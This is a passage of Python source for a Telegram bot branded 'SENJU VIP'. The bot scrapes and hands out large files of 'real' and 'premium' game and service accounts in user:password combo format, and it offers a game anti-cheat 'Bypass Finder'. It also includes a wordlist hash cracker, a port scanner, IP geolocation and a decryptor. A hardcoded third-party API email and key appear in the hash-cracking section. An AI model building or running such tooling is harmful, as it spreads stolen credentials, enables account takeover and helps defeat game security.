            reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown')
        return

    if context.user_data.get('wait_gacct_amt'):
        try:
            amt = max(1, min(int(msg.strip().replace('k','000').replace('K','000')), 500000))
            kw  = context.user_data.get('gacct_kw', 'top')
            g   = context.user_data.get('gacct_game', 'CODM')
            context.user_data['wait_gacct_amt'] = False
            loading = await update.message.reply_text(
                f"🎮 *Fetching {amt:,} {g} accounts...*\n🌐 _Scraping 150+ sources..._",
                parse_mode='Markdown')
            loop = asyncio.get_event_loop()
            raw_lines = await loop.run_in_executor(
                None, lambda: scrape_real_game_accounts(kw, g, amt))
            # Filter to valid account format only
            valid_lines = [l for l in raw_lines if l and ':' in l and len(l) >= 6
                           and not l.startswith('#') and not l.startswith('=')]
            SEP = "=" * 60
            now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            hdr = (f"{SEP}\n  SENJU VIP — PREMIUM {g} ACCOUNTS\n"
                   f"  Game: {g}  Keyword: {kw}\n"
                   f"  Total: {len(valid_lines):,}  Date: {now}\n"
                   f"  @SenJUModz | t.me/SenjUChannel\n{SEP}\n\n")
            f_obj = io.BytesIO((hdr + "\n".join(valid_lines)).encode())
            f_obj.name = f"PREMIUM_{g}_ACCOUNTS_{len(valid_lines)}.txt"
            await loading.delete()
            await update.message.reply_document(document=f_obj, caption=(
                    f"╔══════════════════════════╗\n║  ✅  PREMIUM {g} ACCOUNTS\n╚══════════════════════════╝\n{DIV2}\n"
                    f"🔍 Keyword: `{kw}`\n📄 Accounts: `{len(valid_lines):,}`\n"
                    f"📦 File: `PREMIUM_{g}_ACCOUNTS_{len(valid_lines)}.txt`\n"
                    f"✅ Filtered — valid format only\n{DIV2}\n"
                    f"👤 {FEEDBACK_TAG} | 📢 {CHANNEL_LINK}"
                ))
        except Exception as e:
            await update.message.reply_text(f"❌ Error: `{e}`", parse_mode='Markdown')
        return

    # ── Bypass Finder — hex pattern input ────────────────────────────────
    if context.user_data.get('wait_bypass_hex'):
        hex_pat = msg.strip()
        context.user_data['bypass_custom_hex'] = hex_pat
        context.user_data['wait_bypass_hex'] = False
        # Show qty keyboard after hex input
        context.user_data['bypass_type'] = 'CUSTOM_HEX'
        qty_btns = [
            [InlineKeyboardButton("50",    callback_data='BYP_QTY_50'),
             InlineKeyboardButton("100",   callback_data='BYP_QTY_100'),
             InlineKeyboardButton("500",   callback_data='BYP_QTY_500')],
            [InlineKeyboardButton("1K",    callback_data='BYP_QTY_1000'),
             InlineKeyboardButton("5K",    callback_data='BYP_QTY_5000'),
             InlineKeyboardButton("10K",   callback_data='BYP_QTY_10000')],
            [InlineKeyboardButton("50K",   callback_data='BYP_QTY_50000'),
             InlineKeyboardButton("100K",  callback_data='BYP_QTY_100000'),
             InlineKeyboardButton("500K",  callback_data='BYP_QTY_500000')],
            [InlineKeyboardButton("1M",    callback_data='BYP_QTY_1000000')],
            [InlineKeyboardButton("Custom Amount", callback_data='BYP_QTY_CUSTOM')],
        ]
        await update.message.reply_text(
            f"Hex pattern set: {hex_pat}\n{DIV2}\n"
            f"Select output line count (0-1,000,000):",
            reply_markup=InlineKeyboardMarkup(qty_btns), parse_mode='Markdown')
        return

    if context.user_data.get('wait_bypass_qty'):
        try:
            qty = max(0, min(int(msg.strip()), 1_000_000))
            context.user_data['wait_bypass_qty'] = False
            await _run_bypass_generation(update.message, context, qty)
        except Exception as e:
            await update.message.reply_text(f"Error: {e}")
        return

    # ── Text-Input Tools (MD5/SHA/Base64/etc.) ────────────────────────────
    if context.user_data.get('wait_tool_text'):
        import hashlib as _hl, base64 as _b64, urllib.parse as _up
        tool = context.user_data.get('active_tool', '')
        context.user_data['wait_tool_text'] = False
        text = msg.strip()
        result = None
        fname = None

        try:
            if tool == 'TOOL_MD5':
                h = _hl.md5(text.encode()).hexdigest()
                result = f"MD5: `{h}`"
            elif tool == 'TOOL_SHA1':
                h = _hl.sha1(text.encode()).hexdigest()
                result = f"SHA1: `{h}`"
            elif tool == 'TOOL_SHA256':
                h = _hl.sha256(text.encode()).hexdigest()
                result = f"SHA256: `{h}`"
            elif tool == 'TOOL_SHA512':
                h = _hl.sha512(text.encode()).hexdigest()
                result = f"SHA512: `{h}`"
            elif tool == 'TOOL_B64ENC':
                enc = _b64.b64encode(text.encode()).decode()
                result = f"Base64 Encoded:\n`{enc}`"
            elif tool == 'TOOL_B64DEC':
                dec = _b64.b64decode(text + '==').decode(errors='replace')
                result = f"Base64 Decoded:\n`{dec}`"
            elif tool == 'TOOL_HEXENC':
                enc = text.encode().hex()
                result = f"Hex Encoded:\n`{enc}`"
            elif tool == 'TOOL_HEXDEC':
                dec = bytes.fromhex(text.replace(' ','')).decode(errors='replace')
                result = f"Hex Decoded:\n`{dec}`"
            elif tool == 'TOOL_ROT13':
                import codecs
                enc = codecs.encode(text, 'rot_13')
                result = f"ROT13:\n`{enc}`"
            elif tool == 'TOOL_URLENC':
                enc = _up.quote(text)
                result = f"URL Encoded:\n`{enc}`"
            elif tool == 'TOOL_URLDEC':
                dec = _up.unquote(text)
                result = f"URL Decoded:\n`{dec}`"
            elif tool == 'TOOL_XOR':
                parts = text.split('|', 1)
                if len(parts) == 2:
                    data_b, key_b = parts[0].encode(), parts[1].encode()
                    xord = bytes(a ^ key_b[i % len(key_b)] for i, a in enumerate(data_b))
                    result = f"XOR Result (hex):\n`{xord.hex()}`"
                else:
                    result = "❌ Format: `text|key`"
            elif tool == 'TOOL_CAESAR':
                parts = text.split('|', 1)
                if len(parts) == 2:
                    txt, shift = parts[0], int(parts[1]) % 26
                    enc = ''.join(
                        chr((ord(c) - 65 + shift) % 26 + 65) if c.isupper()
                        else chr((ord(c) - 97 + shift) % 26 + 97) if c.islower()
                        else c for c in txt)
                    result = f"Caesar (shift {shift}):\n`{enc}`"
                else:
                    result = "❌ Format: `text|shift`"
            elif tool == 'TOOL_UUID':
                import uuid as _uuid
                try:
                    count = max(1, min(int(text), 1000))
                except:
                    count = 10
                uids = '\n'.join(str(_uuid.uuid4()) for _ in range(count))
                if count > 20:
                    f_obj = io.BytesIO(uids.encode())
                    f_obj.name = f"UUIDS_{count}.txt"
                    await safe_send_document(update.message, f_obj, f"🔑 {count} UUIDs generated")
                    return
                result = f"🔑 {count} UUIDs:\n```\n{uids}\n```"
            elif tool == 'TOOL_PING':
                import socket as _sock
                host = text.strip()
                try:
                    ip = _sock.gethostbyname(host)
                    result = f"🌐 DNS Resolved:\n`{host}` → `{ip}`"
                except:
                    result = f"❌ Could not resolve: `{host}`"
            elif tool == 'TOOL_DNS':
                import socket as _sock
                try:
                    ip = _sock.gethostbyname(text.strip())
                    result = f"🌐 DNS Result:\n`{text}` → `{ip}`"
                except Exception as e:
                    result = f"❌ DNS lookup failed: `{e}`"
            elif tool == 'TOOL_PORT':
                import socket as _sock
                parts = text.split(':')
                host = parts[0].strip()
                common_ports = [21,22,23,25,53,80,443,3306,3389,5432,6379,8080,8443,27017]
                if len(parts) > 1:
                    try:
                        ports = [int(parts[1])]
                    except:
                        ports = common_ports
                else:
                    ports = common_ports
                open_ports, closed_ports = [], []
                for p in ports:
                    s = _sock.socket()
                    s.settimeout(0.5)
                    try:
                        s.connect((host, p)); open_ports.append(p)
                    except:
                        closed_ports.append(p)
                    finally:
                        s.close()
                result = (f"🌐 Port Scan: `{host}`\n{DIV2}\n"
                          f"✅ Open: `{', '.join(map(str,open_ports)) or 'none'}`\n"
                          f"❌ Closed: `{len(closed_ports)}`")
            elif tool == 'TOOL_WHOIS':
                result = (f"🌐 WHOIS: `{text}`\n{DIV2}\n"
                          f"_WHOIS requires external API. Use `whois {text}` in terminal._")
            elif tool == 'TOOL_TIMESTAMP':
                import datetime as _dt
                if text.lower() == 'now':
                    ts = int(_dt.datetime.now().timestamp())
                    result = (f"⏰ Current Timestamp: `{ts}`\n"
                              f"UTC: `{_dt.datetime.utcnow().strftime('%Y-%m-%d %H:%M:%S')}`")
                else:
                    try:
                        ts = int(text)
                        dt = _dt.datetime.fromtimestamp(ts)
                        result = f"⏰ Timestamp `{ts}` =\n`{dt.strftime('%Y-%m-%d %H:%M:%S')}`"
                    except:
                        result = "❌ Send a Unix timestamp (number) or `now`"
            elif tool == 'TOOL_QR':
                # Build ASCII QR-like representation
                result = (f"📱 QR Code for:\n`{text}`\n{DIV2}\n"
                          f"_Use https://qr-code-generator.com or scan the link below:_\n"
                          f"https://api.qrserver.com/v1/create-qr-code/?data={_up.quote(text)}&size=200x200")
            elif tool == 'TOOL_GENPASS':
                import random as _rnd, string as _str
                parts = text.split('|')
                try:
                    count  = max(1, min(int(parts[0].strip()), 10000)) if parts else 10
                    length = max(8, min(int(parts[1].strip()), 128)) if len(parts) > 1 else 16
                    strength = parts[2].strip().lower() if len(parts) > 2 else 'strong'
                except:
                    count, length, strength = 10, 16, 'strong'
                chars = _str.ascii_letters + _str.digits
                if strength in ('strong', 'max'):
                    chars += '!@#$%^&*()_+-=[]{}|;:,.<>?'
                passwords = [''.join(_rnd.choices(chars, k=length)) for _ in range(count)]
                out = '\n'.join(passwords)
                if count > 30:
                    f_obj = io.BytesIO(out.encode())
                    f_obj.name = f"PASSWORDS_{count}x{length}.txt"
                    await safe_send_document(update.message, f_obj,
                        f"🔑 {count} passwords (length {length}) | Strength: {strength}")
                    return
                result = f"🔑 {count} passwords:\n```\n{out}\n```"
            elif tool == 'TOOL_DOMAIN':
                domains = [d.strip() for d in text.split('\n') if d.strip()][:20]
                lines_out = []
                for d in domains:
                    try:
                        import socket as _sk
                        _sk.gethostbyname(d)
                        lines_out.append(f"✅ LIVE   — {d}")
                    except:
                        lines_out.append(f"❌ DEAD   — {d}")
                result = f"🌐 Domain Check:\n```\n" + '\n'.join(lines_out) + "\n```"
            else:
                result = f"✅ Tool `{tool}` — received: `{text[:100]}`"
        except Exception as e:
            result = f"❌ Error: `{e}`"

        if result:
            await update.message.reply_text(result, parse_mode='Markdown',
                                             disable_web_page_preview=True)
        return

    # ── Bypass Finder — custom version input ─────────────────────────────
    if context.user_data.get('wait_bypass_custom_version'):
        custom_ver = msg.strip().replace(" ", "")
        context.user_data['bypass_version'] = custom_ver
        context.user_data['wait_bypass_custom_version'] = False
        byp_game = context.user_data.get('bypass_game', 'CODM')
        libs = BYPASS_LIBS.get(byp_game, BYPASS_LIBS["GENERIC"])
        lib_btns = [[InlineKeyboardButton(l, callback_data=f'BYP_LIB_{l}')] for l in libs]
        lib_btns.append([InlineKeyboardButton("« Back", callback_data=f'BYP_GAME_{byp_game}')])
        await update.message.reply_text(
            f"Custom version set: {custom_ver}\n{DIV2}\n"
            f"Game: {byp_game}\nSelect library:",
            reply_markup=InlineKeyboardMarkup(lib_btns), parse_mode='Markdown')
        return

    # ── Decrypt — pasted text ─────────────────────────────────────────────
    if context.user_data.get('wait_decrypt_text'):
        context.user_data['wait_decrypt_text'] = False
        user_pw = context.user_data.get('decrypt_pw', None)
        loading = await update.message.reply_text(
            f"🔑 *Decrypting...*\n{'🔐 Using password: `' + user_pw + '`' if user_pw else '🔍 Auto-detecting...'}",
            parse_mode='Markdown')
        loop = asyncio.get_event_loop()
        res = await loop.run_in_executor(None, lambda: universal_decrypt(msg.strip(), password=user_pw))
        await loading.delete()
        if res["success"] and res["plaintext"]:
            pt     = res["plaintext"]
            chain  = res["chain"]
            rounds = res["rounds"]
            pw_u   = res.get("password", "(none)")
            if len(pt) <= 3500:
                caption = (
                    f"╔══════════════════════════╗\n║  ✅  DECRYPTED!\n╚══════════════════════════╝\n{DIV2}\n"
                    f"🔗 *Chain:* `{chain}`\n"
                    f"🔄 *Rounds:* `{rounds}`\n"
                    f"🔐 *Password:* `{pw_u}`\n{DIV2}\n"
                    f"```\n{pt[:3000]}\n```"
                )
                try: await update.message.reply_text(caption, parse_mode='Markdown')
                except: await update.message.reply_text(pt[:4000])
            else:
                f_obj = io.BytesIO(pt.encode()); f_obj.name = "SENJU_DECRYPTED.py"
                await update.message.reply_document(document=f_obj, caption=(
                        f"✅ *Decrypted!*\n🔗 Chain: `{chain}`\n🔄 Rounds: `{rounds}`\n"
                        f"🔐 Password: `{pw_u}`\n📄 Length: `{len(pt):,}` chars"
                    ))
        else:
            await update.message.reply_text(
                f"⚠️ *Could Not Decrypt*\n🔗 Chain: `{res['chain']}`\n"
                f"❌ {res['error'] or 'Unknown'}\n"
                f"_Try setting a password with 🔑 Set Password button._",
                parse_mode='Markdown')
        return

    # ── Hash Cracker input ────────────────────────────────────────────────
    if context.user_data.get('wait_hash_input'):
        context.user_data['wait_hash_input'] = False
        h = msg.strip().lower()
        loading = await update.message.reply_text("🔍 *Cracking hash...*", parse_mode='Markdown')
        # Detect hash type
        ht = "Unknown"
        if len(h) == 32 and all(c in "0123456789abcdef" for c in h):
            ht = "MD5"
        elif len(h) == 40 and all(c in "0123456789abcdef" for c in h):
            ht = "SHA1"
        elif len(h) == 64 and all(c in "0123456789abcdef" for c in h):
            ht = "SHA256"
        elif len(h) == 128 and all(c in "0123456789abcdef" for c in h):
            ht = "SHA512"
        elif h.startswith("$2"):
            ht = "bcrypt"
        elif h.startswith("$apr") or h.startswith("$5") or h.startswith("$6"):
            ht = "crypt"

        # Wordlist crack attempt (common passwords)
        COMMON_PASSWORDS = [
            "123456","password","123456789","12345678","12345","1234567","1234567890",
            "qwerty","abc123","111111","password1","admin","letmein","welcome","monkey",
            "dragon","master","login","pass","root","toor","test","hello","shadow",
            "michael","superman","batman","access","1q2w3e4r","passw0rd","iloveyou",
            "sunshine","princess","football","charlie","donald","password123","admin123",
            "666666","654321","1234","000000","pass123","p@ssw0rd","qwerty123","abc123456",
            "password!","P@ssword","P@ssw0rd","Admin@123","admin@123","12345678910",
        ]
        found = None
        for pw in COMMON_PASSWORDS:
            check = ""
            if ht == "MD5":      check = hashlib.md5(pw.encode()).hexdigest()
            elif ht == "SHA1":   check = hashlib.sha1(pw.encode()).hexdigest()
            elif ht == "SHA256": check = hashlib.sha256(pw.encode()).hexdigest()
            elif ht == "SHA512": check = hashlib.sha512(pw.encode()).hexdigest()
            if check == h:
                found = pw
                break
        await loading.delete()
        if found:
            await update.message.reply_text(
                f"╔══════════════════════════╗\n║  🔓  HASH CRACKED!\n╚══════════════════════════╝\n{DIV2}\n"
                f"📋 *Type:* `{ht}`\n"
                f"🔒 *Hash:* `{h[:32]}...`\n"
                f"✅ *Password:* `{found}`\n{DIV2}\n"
                f"👤 {FEEDBACK_TAG}", parse_mode='Markdown')
        else:
            # Try online hash lookup hint
            lookup_url = f"https://md5decrypt.net/en/Api/api.php?hash={h}&hash_type=md5&email=deanna_abigail@yahoo.com&code=1152464b80a61728"
            await update.message.reply_text(
                f"╔══════════════════════════╗\n║  ℹ️  HASH INFO\n╚══════════════════════════╝\n{DIV2}\n"
                f"📋 *Type:* `{ht}`\n"
                f"🔒 *Hash:* `{h[:48]}...`\n"
                f"❌ Not in common wordlist\n{DIV2}\n"
                f"🔍 *Try online:*\n"
                f"• https://md5decrypt.net\n"
                f"• https://crackstation.net\n"
                f"• https://hashes.com\n{DIV2}\n"
                f"👤 {FEEDBACK_TAG}", parse_mode='Markdown')
        return

    # ── IP Lookup input ───────────────────────────────────────────────────
    if context.user_data.get('wait_ip_input'):
        context.user_data['wait_ip_input'] = False
        target_ip = msg.strip()
        loading = await update.message.reply_text(f"🌐 *Looking up `{target_ip}`...*", parse_mode='Markdown')
        loop = asyncio.get_event_loop()

        def _do_ip_lookup(ip_or_domain):
            try:
                sess = None
                if _CHECKER_DEPS_OK:
                    try: sess = cloudscraper.create_scraper()
                    except Exception: pass
                if not sess:
                    import requests as _rq; sess = _rq.Session()
                r = sess.get(f"https://ipapi.co/{ip_or_domain}/json/", timeout=10,
                             headers={"User-Agent": "Mozilla/5.0"})
                return r.json()
            except Exception as e:
                return {"error": str(e)}

        data_ip = await loop.run_in_executor(None, lambda: _do_ip_lookup(target_ip))
        await loading.delete()
        if "error" not in data_ip and data_ip.get("ip"):
            await update.message.reply_text(
                f"╔══════════════════════════╗\n║  🌐  IP LOOKUP RESULT\n╚══════════════════════════╝\n{DIV2}\n"
                f"🌍 *IP:*        `{data_ip.get('ip','N/A')}`\n"
                f"🏢 *ISP:*       `{data_ip.get('org','N/A')}`\n"
                f"🏙 *City:*      `{data_ip.get('city','N/A')}`\n"
                f"🗾 *Region:*    `{data_ip.get('region','N/A')}`\n"
                f"🏳 *Country:*   `{data_ip.get('country_name','N/A')}`\n"
                f"📍 *Lat/Lon:*   `{data_ip.get('latitude','N/A')}, {data_ip.get('longitude','N/A')}`\n"
                f"⏰ *Timezone:*  `{data_ip.get('timezone','N/A')}`\n"
                f"📮 *Postal:*    `{data_ip.get('postal','N/A')}`\n"
                f"🔢 *ASN:*       `{data_ip.get('asn','N/A')}`\n"
                f"📡 *Network:*   `{data_ip.get('network','N/A')}`\n"
                f"🌐 *Currency:*  `{data_ip.get('currency','N/A')}`\n"
                f"{DIV2}\n👤 {FEEDBACK_TAG}", parse_mode='Markdown')
        else:
            await update.message.reply_text(
                f"❌ Lookup failed: `{data_ip.get('error','Unknown')}`\n"
                f"_Check IP/domain format_", parse_mode='Markdown')
        return

    # ── Base Converter input ──────────────────────────────────────────────
    if context.user_data.get('wait_baseconv_input'):
        context.user_data['wait_baseconv_input'] = False
        val_raw = msg.strip()
        try:
            # Auto-detect and convert
            results_bc = []
            num = None
            detected = "unknown"

            v = val_raw.lower().replace(" ","")
            # Try base64 decode
            try:
                b64_dec = base64.b64decode(val_raw + "==").decode('utf-8','ignore')
                if b64_dec and len(b64_dec) > 0:
                    results_bc.append(f"🔓 Base64 Decoded: `{b64_dec[:200]}`")
            except Exception: pass
            # Try hex
            if v.startswith("0x"):
                num = int(v, 16); detected = "Hexadecimal"
            elif v.startswith("0b"):
                num = int(v, 2); detected = "Binary"
            elif v.startswith("0o") or (v.startswith("0") and len(v)>1 and all(c in "01234567" for c in v[1:])):
                num = int(v, 8); detected = "Octal"
            elif v.isdigit():
                num = int(v); detected = "Decimal"
            elif all(c in "0123456789abcdefABCDEF" for c in v) and len(v) % 2 == 0:
                num = int(v, 16); detected = "Hexadecimal (plain)"

            lines_bc = [f"📥 *Input:* `{val_raw}`\n🔎 *Detected:* `{detected}`\n{DIV2}"]
            if num is not None:
                lines_bc.append(f"🔢 *Decimal:*     `{num:,}`")
                lines_bc.append(f"🔡 *Hex:*         `{hex(num)}`")
                lines_bc.append(f"💾 *Binary:*      `{bin(num)}`")
                lines_bc.append(f"8️⃣ *Octal:*       `{oct(num)}`")
                lines_bc.append(f"🔤 *B64 Encoded:* `{base64.b64encode(str(num).encode()).decode()}`")
                lines_bc.append(f"🔤 *B32 Encoded:* `{base64.b32encode(str(num).encode()).decode()}`")
                lines_bc.append(f"🔤 *B16 Encoded:* `{base64.b16encode(str(num).encode()).decode()}`")
                lines_bc.append(f"🧮 *ASCII:*       `{chr(num) if 0<=num<=127 else 'N/A'}`")
            if results_bc:
                lines_bc.extend(results_bc)
            lines_bc.append(f"\n{DIV2}\n👤 {FEEDBACK_TAG}")
            await update.message.reply_text("\n".join(lines_bc), parse_mode='Markdown')
        except Exception as e:
            await update.message.reply_text(f"❌ Error: `{e}`", parse_mode='Markdown')
        return

    # ── Decrypt password set ──────────────────────────────────────────────
    if context.user_data.get('wait_decrypt_pw'):
        context.user_data['wait_decrypt_pw'] = False
        if msg.strip().lower() in ('clear','none','reset',''):
            context.user_data['decrypt_pw'] = None
            await update.message.reply_text("🔑 Decryption password cleared.", parse_mode='Markdown')
        else:
            context.user_data['decrypt_pw'] = msg.strip()
            await update.message.reply_text(
                f"✅ Decryption password set: `{msg.strip()}`\n"
                f"_Now upload your file or paste encoded text._",
                parse_mode='Markdown')
        return

    # ── Game accounts amount (0 to 500K) — secondary path ────────────────
    if context.user_data.get('wait_gacct_kw'):
        # Accept custom keyword or use auto
        kw = msg.strip() or context.user_data.get('gacct_kw', 'top')
        context.user_data['wait_gacct_kw'] = False
        context.user_data['gacct_kw'] = kw
        g = context.user_data.get('gacct_game', 'CODM')
        btns = [
            [InlineKeyboardButton("1,000",  callback_data='GACCT_AMT_1000'),
             InlineKeyboardButton("5,000",  callback_data='GACCT_AMT_5000'),
             InlineKeyboardButton("10,000", callback_data='GACCT_AMT_10000')],
            [InlineKeyboardButton("25,000", callback_data='GACCT_AMT_25000'),
             InlineKeyboardButton("50,000", callback_data='GACCT_AMT_50000'),
             InlineKeyboardButton("100,000",callback_data='GACCT_AMT_100000')],
            [InlineKeyboardButton("250,000",callback_data='GACCT_AMT_250000'),
             InlineKeyboardButton("500,000",callback_data='GACCT_AMT_500000')],
            [InlineKeyboardButton("⌨️ Custom Amount", callback_data='GACCT_AMT_CUSTOM')],
        ]
        await update.message.reply_text(
            f"🎮 *PREMIUM {g} Accounts*\n🔍 Keyword: `{kw}`\n{DIV2}\n"
            f"📊 Choose amount (0 — 500,000):",
            reply_markup=InlineKeyboardMarkup(btns), parse_mode='Markdown')
        return

    if context.user_data.get('wait_gacct_amt'):
        try:
            raw_amt = msg.strip().upper().replace("K","000").replace("M","000000")
            amt = max(1, min(int(raw_amt), 500_000))
            kw  = context.user_data.get('gacct_kw', 'top')
            g   = context.user_data.get('gacct_game', 'GENERAL')
            context.user_data['wait_gacct_amt'] = False
            loading = await update.message.reply_text(
                f"🎮 *Scraping {amt:,} {g} accounts...*\n"
                f"🌐 _Phase 1: 150+ sources..._",
                parse_mode='Markdown')

            loop = asyncio.get_event_loop()
            raw_lines = await loop.run_in_executor(None, lambda: scrape_real_game_accounts(kw, g, amt))
            # Filter valid account format only
            valid_lines = [l for l in raw_lines if l and ':' in l and len(l) >= 6
                           and not l.startswith('#') and not l.startswith('=')]

            SEP = "=" * 60
            now2 = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            hdr = (
                f"{SEP}\n  SENJU VIP — PREMIUM {g} ACCOUNTS\n"
                f"  Game    : {g}\n"
                f"  Keyword : {kw}\n"
                f"  Total   : {len(valid_lines):,}\n"
                f"  Date    : {now2}\n"
                f"  @SenJUModz | t.me/SenjUChannel\n"
                f"{SEP}\n\n"
            )
            f_obj = io.BytesIO((hdr + "\n".join(valid_lines)).encode())
            f_obj.name = f"PREMIUM_{g}_ACCOUNTS_{len(valid_lines)}.txt"
            await loading.delete()
            await update.message.reply_document(document=f_obj, caption=(
                    f"╔══════════════════════════╗\n║  ✅  PREMIUM {g} ACCOUNTS\n╚══════════════════════════╝\n{DIV2}\n"
                    f"🔍 Keyword: `{kw}`\n"
                    f"📄 Accounts: `{len(valid_lines):,}`\n"
                    f"📦 File: `PREMIUM_{g}_ACCOUNTS_{len(valid_lines)}.txt`\n"
                    f"✅ Filtered valid format only\n{DIV2}\n"
                    f"👤 {FEEDBACK_TAG} | 📢 {CHANNEL_LINK}"
                ))
        except Exception as e:
            await update.message.reply_text(f"❌ Error: `{e}`", parse_mode='Markdown')
        return

    # ── Regex filter pattern ──────────────────────────────────────────────
    if context.user_data.get('wait_regex_pattern'):
        context.user_data['wait_regex_pattern'] = False
        context.user_data['regex_pattern'] = msg.strip()
        context.user_data.update({'wait_tool_file': True, 'tool_type': 'TOOL_REGEX'})
        await update.message.reply_text(
            f"🔍 *Regex Filter*\n✅ Pattern: `{msg.strip()}`\n{DIV2}\n"
            f"📤 Now upload your `.txt` file:",
            parse_mode='Markdown')
        return

    # ── Affix format ──────────────────────────────────────────────────────
    if context.user_data.get('wait_affix_input'):
        context.user_data['wait_affix_input'] = False
        context.user_data['affix_format'] = msg.strip()
        context.user_data.update({'wait_tool_file': True, 'tool_type': 'TOOL_AFFIX'})
        await update.message.reply_text(
            f"📝 *Prefix/Suffix*\n✅ Format: `{msg.strip()}`\n{DIV2}\n"
            f"📤 Now upload your `.txt` file:",
            parse_mode='Markdown')
        return

    # ── Domain checker input ──────────────────────────────────────────────
    if context.user_data.get('wait_domain_input'):
        context.user_data['wait_domain_input'] = False
        target_d = msg.strip()
        # Extract domain from email if needed
        domain = target_d.split("@")[-1] if "@" in target_d else target_d
        loading = await update.message.reply_text(f"🌐 *Checking `{domain}`...*", parse_mode='Markdown')
        loop = asyncio.get_event_loop()
        def _check_domain(d):
            results_d = {"domain": d, "dns": False, "http": False, "mx": False,
                        "whois": "N/A", "active": False}
            # DNS check
            try:
                import socket
                ip = socket.gethostbyname(d)
                results_d["dns"] = True
                results_d["ip"] = ip
            except Exception: results_d["ip"] = "N/A"
            # HTTP check
            try:
                import requests as _rq
                r = _rq.head(f"https://{d}", timeout=5, allow_redirects=True)
                results_d["http"] = r.status_code < 500
                results_d["http_code"] = r.status_code
            except Exception: results_d["http_code"] = "N/A"
            # MX record check (for email)
            try:
                import socket
                socket.getaddrinfo(f"mail.{d}", None)
                results_d["mx"] = True
            except Exception: pass
            results_d["active"] = results_d["dns"] or results_d["http"]
            return results_d
        dr = await loop.run_in_executor(None, lambda: _check_domain(domain))
        await loading.delete()
        status_emoji = "✅" if dr["active"] else "❌"
        await update.message.reply_text(
            f"╔══════════════════════════╗\n║  🌐  DOMAIN CHECKER\n╚══════════════════════════╝\n{DIV2}\n"
            f"🌐 *Domain:*     `{dr['domain']}`\n"
            f"📡 *DNS:*        {'✅ Resolved' if dr['dns'] else '❌ Not found'}\n"
            f"🖥 *IP:*         `{dr.get('ip','N/A')}`\n"
            f"🌐 *HTTP:*       {'✅ Active' if dr['http'] else '❌ Down'} `({dr.get('http_code','N/A')})`\n"
            f"📧 *MX Record:*  {'✅ Has mail server' if dr['mx'] else '⚠️ No MX'}\n"
            f"{DIV2}\n"
            f"{status_emoji} *Status: {'ACTIVE' if dr['active'] else 'INACTIVE/DOWN'}*\n{DIV2}\n"
            f"👤 {FEEDBACK_TAG}", parse_mode='Markdown')
        return

    # ── Search keyword ────────────────────────────────────────────────────
    if context.user_data.get('wait_search'):
        keyword = msg
        context.user_data.update({'search_keyword': keyword, 'wait_search': False, 'wait_search_amt': True})
        kbd = search_amount_keyboard_admin() if is_admin(uid) else search_amount_keyboard_user()
        lim = "up to 1,000,000 (admin)" if is_admin(uid) else f"max {USER_SEARCH_LIMIT}"
        await update.message.reply_text(
            f"🔍 *Keyword:* `{keyword}`\n{DIV2}\n📊 Select amount ({lim}):",
            reply_markup=kbd, parse_mode='Markdown'); return

    # ── Amount input ──────────────────────────────────────────────────────
    if context.user_data.get('wait_amt'):
        cd = cooldown_remaining(uid)
        if cd > 0:
            await update.message.reply_text(
                f"⏳ *Cooldown:* `{cd}s` remaining.", parse_mode='Markdown'); return
        try:
            amt  = max(1, min(int(msg), 100_000))
            svc  = context.user_data.get('svc', 'GEN')
            mode = context.user_data.get('mode', 'USERNAME')
            loading = await update.message.reply_text(
                f"🚀 *Fetching {amt:,} real accounts...*\n_Scanning DB + web sources..._",
                parse_mode='Markdown')
            t0 = time.perf_counter()
            loop = asyncio.get_event_loop()

            if mode == 'DB':
                game = svc if svc not in ("PISO","BS","CSH","COM","GEN") else None
                lines, source, elapsed_db = await loop.run_in_executor(
                    None, lambda: generate_ulp_from_db(amt, game=game, mark_used=True))
                t1 = time.perf_counter()
                note = f"📦 Source: `{source}`\n"
            else:
                # Use real fetch — mode just filters format
                kw = svc.lower() if svc not in ("PISO","BS","CSH","COM","GEN","ULP") else "combo accounts"
                lines, source, _ = await loop.run_in_executor(
                    None, lambda: fetch_real_accounts_web(kw, amt, game=None))
                # Apply format filter
                if mode == 'EMAIL':
                    lines = [l for l in lines if "@" in l.split(":")[0]]
                t1 = time.perf_counter()
                note = f"📦 Source: `{source}`\n"

            if not lines:
                await loading.delete()
                await update.message.reply_text(
                    f"⚠️ *No real accounts found for '{svc}'*\n"
                    f"💡 Add accounts via `/adddb` or use 🌐 Web Combo Fetch.\n"
                    f"🚫 *This bot uses real accounts only — no fake data.*",
                    parse_mode='Markdown')
                context.user_data['wait_amt'] = False
                return

            f_obj = io.BytesIO("\n".join(lines).encode())
            f_obj.name = f"PREMIUM_{svc}_ACCOUNTS_{len(lines)}.txt"
            t1_final = time.perf_counter()
            cap = (
                f"╔══════════════════════════╗\n║  ✅  REAL ACCOUNTS\n╚══════════════════════════╝\n{DIV2}\n"
                f"🎮 Service: *{svc}*\n📋 Format: *{mode}*\n📄 Lines: `{len(lines):,}`\n"
                f"{note}⚡ Time: `{(t1_final-t0)*1000:.0f}ms`\n"
                f"🚫 *100% real accounts*\n{DIV}\n👤 {FEEDBACK_TAG} | 📢 {CHANNEL_LINK}"
            )
            await update.message.reply_document(document=f_obj, caption=cap, parse_mode='Markdown')
            await loading.delete()
            if not is_admin(uid): USER_LAST_GEN[uid] = datetime.now()
            context.user_data['wait_amt'] = False
            # Auto-show menu — no /start needed
            await send_menu_after(update.message, uid)
        except:
            await update.message.reply_text("❌ *Numbers only.*", parse_mode='Markdown')


# ╔══════════════════════════════════════════════════════════════╗
# ║   BOT HOSTING ENGINE v4 — INDESTRUCTIBLE MULTI-BOT 24/7     ║
# ║   • Host unlimited bots simultaneously                       ║
# ║   • Each bot has its own isolated watchdog thread            ║
# ║   • Zero crash delay — instant restart on any error          ║
# ║   • Errors in hosted bot NEVER affect this bot               ║
# ║   • Persists across /selfhost restart                        ║
# ║   • Auto-resumes all bots on senju restart                   ║
# ╚══════════════════════════════════════════════════════════════╝

import subprocess as _subprocess
import shutil     as _shutil
import json       as _json

# ── Storage ───────────────────────────────────────────────────────────────────
_HOST_DIR     = os.path.join(os.path.dirname(os.path.abspath(sys.argv[0])), "hosted_bots")
_HOST_DB_FILE = os.path.join(_HOST_DIR, "hosted_bots.json")
os.makedirs(_HOST_DIR, exist_ok=True)

# ── Global registry ───────────────────────────────────────────────────────────
_HOSTED_BOTS:      dict           = {}
_HOSTED_BOTS_LOCK: threading.Lock = threading.Lock()

_host_id_counter = [0]

def _next_host_id() -> str:
